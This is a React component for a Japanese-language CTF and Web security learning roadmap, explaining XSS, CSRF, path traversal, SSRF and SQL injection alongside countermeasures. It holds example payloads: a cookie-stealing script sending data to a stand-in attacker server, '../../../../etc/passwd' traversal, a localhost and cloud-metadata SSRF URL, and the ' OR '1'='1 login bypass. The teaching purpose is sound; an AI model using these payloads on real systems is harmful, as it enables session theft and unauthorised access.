import { useState, useEffect } from "react";
import { motion, AnimatePresence } from "motion/react";
import { ArrowUp } from "lucide-react";
import { TreeNode } from "./components/TreeNode";
import { ContentSection } from "./components/ContentSection";

export default function App() {
  const [showBackToTop, setShowBackToTop] = useState(false);

  useEffect(() => {
    const handleScroll = () => {
      setShowBackToTop(window.scrollY > 600);
    };

    window.addEventListener("scroll", handleScroll);
    return () => window.removeEventListener("scroll", handleScroll);
  }, []);

  const scrollToSection = (id: string) => {
    const element = document.getElementById(id);
    if (element) {
      element.scrollIntoView({ behavior: "smooth", block: "start" });
    }
  };

  const scrollToTop = () => {
    window.scrollTo({ top: 0, behavior: "smooth" });
  };

  return (
    <div className="min-h-screen bg-gradient-to-br from-gray-50 to-blue-50">
      {/* Header Tree Diagram */}
      <header className="bg-white border-b border-gray-200 shadow-sm py-12">
        <div className="container mx-auto px-4">
          <h1 className="text-center mb-12">Web Security / CTF 学習ロードマップ</h1>

          {/* Tree Structure */}
          <div className="flex justify-center overflow-x-auto pb-8 px-4">
            <div className="inline-block min-w-max">
              <TreeNode label="Web問題の概要" onClick={() => scrollToSection("intro")}>
                {/* クライアントサイド */}
                <TreeNode label="クライアントサイド（ブラウザ側）" onClick={() => scrollToSection("client-side")}>
                  <TreeNode label="クライアントサイド：基礎技術（HTML/CSS/JS）" onClick={() => scrollToSection("html-css-js")}>
                    <TreeNode label="XSS" onClick={() => scrollToSection("xss")} />
                    <TreeNode label="CSRF" onClick={() => scrollToSection("csrf")} />
                  </TreeNode>
                </TreeNode>

                {/* サーバーサイド */}
                <TreeNode label="サーバーサイド" onClick={() => scrollToSection("server-side")}>
                  <TreeNode label="パストラバーサル" onClick={() => scrollToSection("path-traversal")} />
                  <TreeNode label="SSRF" onClick={() => scrollToSection("ssrf")} />
                  <TreeNode label="データベース管理 (SQL / NoSQL)" onClick={() => scrollToSection("database")}>
                    <TreeNode label="SQLインジェクション (SQLi)" onClick={() => scrollToSection("sqli")} />
                  </TreeNode>
                </TreeNode>
              </TreeNode>
            </div>
          </div>
        </div>
      </header>

      {/* Content Sections */}
      <main className="container mx-auto px-4 py-16">
        <ContentSection id="intro" title="このサイトについて">
          <p>
            このサイトはCTFのWebジャンルに特化した、学習ロードマップ（マインドマップ）ツールです。Webというジャンルは幅広いためここでは各ジャンルの紹介、軽い説明をします。全体像を掴み、気になる部分を調べるなどして掘り下げていってもらえたらと思います。解いている問題がどのジャンルに当てはまるか考えると理解がしやすくなります。
          </p>

          <h3 className="mt-6 font-bold text-lg">CTFを通して将来に役立つこと</h3>
          <p>
            CTFのWeb問題を解くことで、Webの仕組みに関する知識、セキュリティに関する知識が身についていきます。将来セキュリティの仕事をする場合はもちろん、開発系の仕事をするにあたってもこれらの背景知識を持っていることは強みとなります。
          </p>

          <h3 className="mt-6 font-bold text-lg">わからないことが出てきた時</h3>
          <p>
            主な手段として、調べる・有識者やAIに聞く・学習教材を利用する、があります。調べる際は「"ジャンル" CTF」や「"サイトの名前" "問題名" Writeup(解法)」と検索して、わからない単語が出てきたらその都度調べていくことで少しずつ知識がついていきます。また、AIも概念の理解や書いてあるコードの解説などにおいて大いに役に立ちます。内容が難しくなるにつれて回答の正しさも曖昧になってくるのですが大まかな理解には良いと思います。教材としてはWeb Security Academyを強く勧めますが全部英語なので苦手な方は少し覚悟が必要です(日本語訳、解説にAIを使うのも一つの手段かと)。
          </p>
        </ContentSection>

        <ContentSection id="client-side" title="クライアントサイド（ブラウザ側）">
          <p>
            クライアントサイドとは、サービスを利用するユーザーの手元にある「ブラウザ（ChromeやSafariなど）」と、その中で動く処理全般を指します。Webサイトにアクセスしたとき、ブラウザはサーバーからデータを受け取り、ユーザーが操作できる画面をその場で組み立てています。ブラウザには、ユーザーの個人情報やログイン状態を保護するため、「アクセスしているサイトごとにデータを隔離する」という厳格なセキュリティルール（仕様）が備わっています。
          </p>
          <p>
            攻撃者はサーバーを直接ハッキングするのではなく、この「ブラウザの仕様やルールの隙」を突きます。罠サイトなどを用いて一般ユーザーのブラウザを騙し、そのユーザーが持っている正規の権限（ログイン状態など）を悪用して、身代わりで不正な操作を実行させたり、情報を盗み出したりします。
          </p>
        </ContentSection>

        <ContentSection id="html-css-js" title="クライアントサイド：基礎技術（HTML/CSS/JS）">
          <p><strong>HTML:</strong> ページの文字やボタンなどの「骨組み」を定義する言語。</p>
          <p><strong>CSS:</strong> 色や配置、アニメーションなどの「見た目」を装飾する言語。</p>
          <p><strong>JavaScript:</strong> ボタンを押したときの動きや、サーバーとの自動通信などを制御する「頭脳」となる言語。</p>

          <h3 className="mt-6 font-bold text-lg">主な脆弱性・攻撃手法</h3>
          <p>
            クライアントサイドの攻撃の多くは、「ターゲットとなる一般ユーザー」を罠サイトに誘導することから始まります。攻撃者はサーバーを直接ハッキングするのではなく、ブラウザの仕組みやWebサイトの設定ミスを悪用して、一般ユーザーのブラウザに「意図しない不正な操作」を身代わりで実行させます。CTFでは、自分が用意した悪意あるコードを、問題サーバー内にいる「模擬被害者（Botと呼ばれる自動巡回プログラム）」のブラウザに踏ませることでFlagを奪取する、という形式が定番です。
          </p>
        </ContentSection>

        <ContentSection id="xss" title="XSS (クロスサイトスクリプティング)">
          <p>
            Webサイトの入力フォームやURLのパラメータに、悪意あるJavaScriptコードを注入し、それを閲覧したユーザーのブラウザ上で勝手にスクリプトを実行させる極めて強力な脆弱性です。
          </p>

          <div className="bg-blue-50 p-4 rounded-lg border-l-4 border-blue-400">
            <h4 className="font-bold mb-2">具体例</h4>
            <p>
              掲示板に <code className="bg-white px-2 py-1 rounded text-sm">&lt;script&gt;fetch('http://攻撃者のサーバー/?cookie='+document.cookie)&lt;/script&gt;</code> と書き込みます。これを見た別のユーザー（またはCTFのBot）のブラウザがこのコードを実行してしまい、ログイン状態を証明する秘密の鍵（セッションCookie）が攻撃者に送信されてしまいます。
            </p>
          </div>

          <div className="bg-green-50 p-4 rounded-lg border-l-4 border-green-400 mt-4">
            <h4 className="font-bold mb-2">対策</h4>
            <p>
              ユーザーからの入力に含まれる &lt; や &gt; といった特殊文字を、単なる文字列として表示されるように無害化（エスケープ処理 / サニタイズ）すること。また、許可されたスクリプト以外を実行させない「CSP（Content Security Policy）」ヘッダーをサーバーから返すことが有効です。また、同一生成元ポリシー（Same-Origin Policy: SOP）」という、異なるサイト間のデータ勝手読みを禁止するブラウザの基本防衛ルールがあることなども知っておくと良いでしょう。
            </p>
          </div>
        </ContentSection>

        <ContentSection id="csrf" title="CSRF (クロスサイトリクエストフォージェリ)">
          <p>
            ログイン中の「正規ユーザー」を罠サイトに誘導し、そのユーザーが気づかないうちに、重要な操作（パスワード変更、お金の送金、設定変更など）のバグを含んだリクエストを、本物のサイトに向けて強制的に送信させる攻撃です。
          </p>

          <div className="bg-blue-50 p-4 rounded-lg border-l-4 border-blue-400">
            <h4 className="font-bold mb-2">具体例</h4>
            <p>
              ログイン状態のCookieは、ブラウザの仕様で「そのサイトへの通信」の際に自動で添付されます。罠サイトに埋め込まれた隠しフォームが、勝手に本物サイトの「パスワード変更URL」へデータを送信すると、本物サイト側は「ログイン中の本人からの正しいリクエスト」だと誤認して処理を受け入れてしまいます。
            </p>
          </div>

          <div className="bg-green-50 p-4 rounded-lg border-l-4 border-green-400 mt-4">
            <h4 className="font-bold mb-2">対策</h4>
            <p>
              リクエストが罠サイトから来たものではないかを確認するため、画面ごとに使い捨てのランダムな文字列（CSRFトークン）を発行して検証すること。または、Cookieの「SameSite属性」を厳格に設定し、別サイトからの通信にはCookieを乗せないようにブラウザに命じることです。
            </p>
          </div>
        </ContentSection>

        <ContentSection id="server-side" title="サーバーサイド">
          <p>
            サーバーサイドとは、ユーザーの画面（ブラウザ）からは絶対に見えない、インターネットの裏側で動いている処理全般を指します。ユーザーから送られてきたデータを受け取り、計算処理を行ったり、ファイルを読み書きしたり、データベースと通信したりして、最終的な結果だけをブラウザに送り返す役割を持っています。
          </p>
          <p>
            サーバーサイドのプログラムは、PHP、Python、Node.js、Goなどのプログラミング言語で記述されます。ユーザーの画面には処理結果しか映らないため、裏側でどんなプログラムが動いているかを推測する「暗闇のパズル」のような攻略になります。
          </p>

          <h3 className="mt-6 font-bold text-lg">主な脆弱性</h3>
          <p>
            プログラムの書き方に不備があると、攻撃者から送られた特定のキーワードを「プログラムのデータ」ではなく「サーバーへの命令（コマンド）」として誤認して実行してしまい、サーバー内の秘密ファイル（flag.txtなど）を読み取られたり、サーバーそのものを乗っ取られたりします。
          </p>
        </ContentSection>

        <ContentSection id="path-traversal" title="パストラバーサル">
          <p>
            サーバーが指定されたファイルを読み込んでユーザーに返す機能において、ファイル名の中に「一つ上のディレクトリ（フォルダ）」を意味する <code className="bg-white px-2 py-1 rounded text-sm">../</code> という特殊な文字列を注入することで、公開を想定していないシステムファイルへのアクセスを許してしまう脆弱性です。
          </p>

          <div className="bg-blue-50 p-4 rounded-lg border-l-4 border-blue-400">
            <h4 className="font-bold mb-2">具体例</h4>
            <p>
              画像を表示するURL <code className="bg-white px-2 py-1 rounded text-sm">view.php?file=cat.jpg</code> があるとします。プログラムの内部が <code className="bg-white px-2 py-1 rounded text-sm">show('/var/www/images/' + file)</code> となっていた場合、パラメータを <code className="bg-white px-2 py-1 rounded text-sm">../../../../etc/passwd</code> や <code className="bg-white px-2 py-1 rounded text-sm">../../../../flag.txt</code> に書き換えることで、サーバーのルートディレクトリまで遡り、秘密のファイルを強制的に読み出させることができます。
            </p>
          </div>

          <div className="bg-green-50 p-4 rounded-lg border-l-4 border-green-400 mt-4">
            <h4 className="font-bold mb-2">対策</h4>
            <p>
              ユーザーが指定した文字列を直接ファイルパスの組み立てに使用しないこと。ファイル名をデータベースの連番ID（例: file=1）で管理するか、入力値から <code className="bg-white px-2 py-1 rounded text-sm">../</code> や <code className="bg-white px-2 py-1 rounded text-sm">/</code> などのパス区切り文字を完全に排除・検証するロジックを入れます。
            </p>
          </div>
        </ContentSection>

        <ContentSection id="ssrf" title="SSRF (サーバーサイドリクエストフォージェリ)">
          <p>
            サーバーに「任意のURL」を指定してデータを取ってこさせる機能（画像URLのプレビュー機能など）を悪用し、外部からは絶対にアクセスできない「サーバーの身内だけがアクセスできる内部ネットワーク」へ、サーバー自身の手で攻撃リクエストを送信させる手法です。
          </p>

          <div className="bg-blue-50 p-4 rounded-lg border-l-4 border-blue-400">
            <h4 className="font-bold mb-2">具体例</h4>
            <p>
              <code className="bg-white px-2 py-1 rounded text-sm">http://example.com/preview?url=http://localhost:8080/admin</code> と指定します。外部の攻撃者は直接 <code className="bg-white px-2 py-1 rounded text-sm">localhost:8080</code>（内部管理者ページ）にアクセスできませんが、被害サーバー自身にアクセスさせることで、その結果（Flagなど）を攻撃者の画面に映し出すことができます。特にクラウド環境（AWSなど）では、インスタンスの機密情報を管理する特殊な内部URL（169.254.169.254）を狙うのがCTFの定石です。
            </p>
          </div>

          <div className="bg-green-50 p-4 rounded-lg border-l-4 border-green-400 mt-4">
            <h4 className="font-bold mb-2">対策</h4>
            <p>
              サーバーがリクエストを送る先のURL（ドメインやIPアドレス）を事前に決めた信頼できるリスト（ホワイトリスト）だけに制限すること。また、127.0.0.1 や 10.0.0.0/8 などのプライベートIPアドレスへの通信をプログラムレベルで完全に遮断します。
            </p>
          </div>
        </ContentSection>

        <ContentSection id="database" title="データベース管理 (SQL / NoSQL)">
          <p>
            <strong>技術の解説:</strong> データベースとは、大量のユーザー情報、パスワード、ブログの記事データなどを安全に整理して保管しておくための場所です。「ユーザー名:パスワード」といった情報を一つ一つ保存するより表のようにまとめた方が管理しやすいことは理解できるでしょう。 <strong>SQL（Structured Query Language）</strong> とは、そのまとまったデータに対して「データを追加して」「ユーザー名がadminのデータを検索して」といった命令を下すための、データベース専用の共通言語です。
          </p>
          <p>
            <strong>脆弱性・攻撃手法への繋がり（例：SQLインジェクション）:</strong> 通常、Webアプリはユーザーが入力した文字（例：検索キーワード）をSQLの文章にはめ込んで倉庫に命令を送ります。このとき、入力値にSQLの特殊な記号（' や OR など）を混ぜられると、命令の構造そのものが書き換わってしまいます。その結果、パスワードを知らなくてもログインを突破できたり、倉庫の中にある全ユーザーの機密データやFlagを丸ごと画面に吐き出させたりすることが可能になります。
          </p>
        </ContentSection>

        <ContentSection id="sqli" title="SQLインジェクション (SQLi)">
          <p>
            アプリケーションがデータベースへクエリ（命令文）を発行する際、ユーザーの入力値がSQLの「構造そのもの」を破壊・改ざんしてしまう脆弱性です。未公開データの窃取や、ログイン認証のバイパス、最悪の場合はデータの書き換え・削除が行われます。
          </p>

          <div className="bg-blue-50 p-4 rounded-lg border-l-4 border-blue-400">
            <h4 className="font-bold mb-2">具体例</h4>
            <p>
              ログイン画面のユーザー名入力欄に <code className="bg-white px-2 py-1 rounded text-sm">' OR '1'='1</code> と入力します。内部のSQLが <code className="bg-white px-2 py-1 rounded text-sm">SELECT * FROM users WHERE username = '[入力値]' AND password = '...'</code> だった場合、完成するSQLは <code className="bg-white px-2 py-1 rounded text-sm">WHERE username = '' OR '1'='1'</code> となり、パスワードの確認を無視して必ず条件が真になってしまい、パスワードを知らなくても管理者アカウントでログインが成功（認証バイパス）します。また、CTFでは画面に結果が出ない場合に「1文字目が 'f' なら5秒待て」という命令を送り込んで時間を計測する「Blind SQLi」という高度な技術も多用されます。
            </p>
          </div>

          <div className="bg-green-50 p-4 rounded-lg border-l-4 border-green-400 mt-4">
            <h4 className="font-bold mb-2">対策</h4>
            <p>
              「静的プレースホルダ（パラメータ化クエリ）」を徹底すること。SQLの『命令文の骨組み』をはじめに確定させ、ユーザーの入力値は後から純粋な『データ（値）』としてのみ割り当てることで、入力値がSQLの命令として解釈される危険を根本から排除します。
            </p>
          </div>
        </ContentSection>
      </main>

      {/* Floating Back to Top Button */}
      <AnimatePresence>
        {showBackToTop && (
          <motion.button
            initial={{ opacity: 0, scale: 0.8 }}
            animate={{ opacity: 1, scale: 1 }}
            exit={{ opacity: 0, scale: 0.8 }}
            onClick={scrollToTop}
            className="fixed bottom-8 right-8 p-4 bg-blue-600 text-white rounded-full shadow-lg hover:bg-blue-700 transition-colors cursor-pointer z-50"
            whileHover={{ scale: 1.1 }}
            whileTap={{ scale: 0.95 }}
          >
            <ArrowUp size={24} />
            <span className="sr-only">マップに戻る</span>
          </motion.button>
        )}
      </AnimatePresence>
    </div>
  );
}